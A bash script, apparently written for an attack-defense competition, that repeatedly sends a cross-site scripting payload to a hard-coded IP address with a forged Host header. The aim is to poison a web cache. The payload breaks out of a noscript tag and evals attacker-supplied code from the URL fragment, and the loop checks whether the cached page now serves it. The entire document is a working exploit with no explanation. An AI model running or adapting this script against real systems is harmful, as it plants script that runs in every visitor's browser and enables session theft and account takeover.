#!/bin/bash
T2="$1"; PAYLOAD='<p title="</noscript><img src=x onerror=setTimeout(eval(decodeURIComponent(location.hash.slice(1))),300)>">'
while true; do
  R=$(curl -sS -D - -o /tmp/rep.html -H 'Host: cache:8080' --get --data-urlencode "team=$T2" --data-urlencode "html=$PAYLOAD" http://136.71.2.216:6012/studio | grep -i '^X-Cache-Status' | tr -d '\r')
  echo "$(date -u +%H:%M:%S) $R $(grep -c 'onerror=' /tmp/rep.html)"
  sleep ${INTERVAL:-300}
done
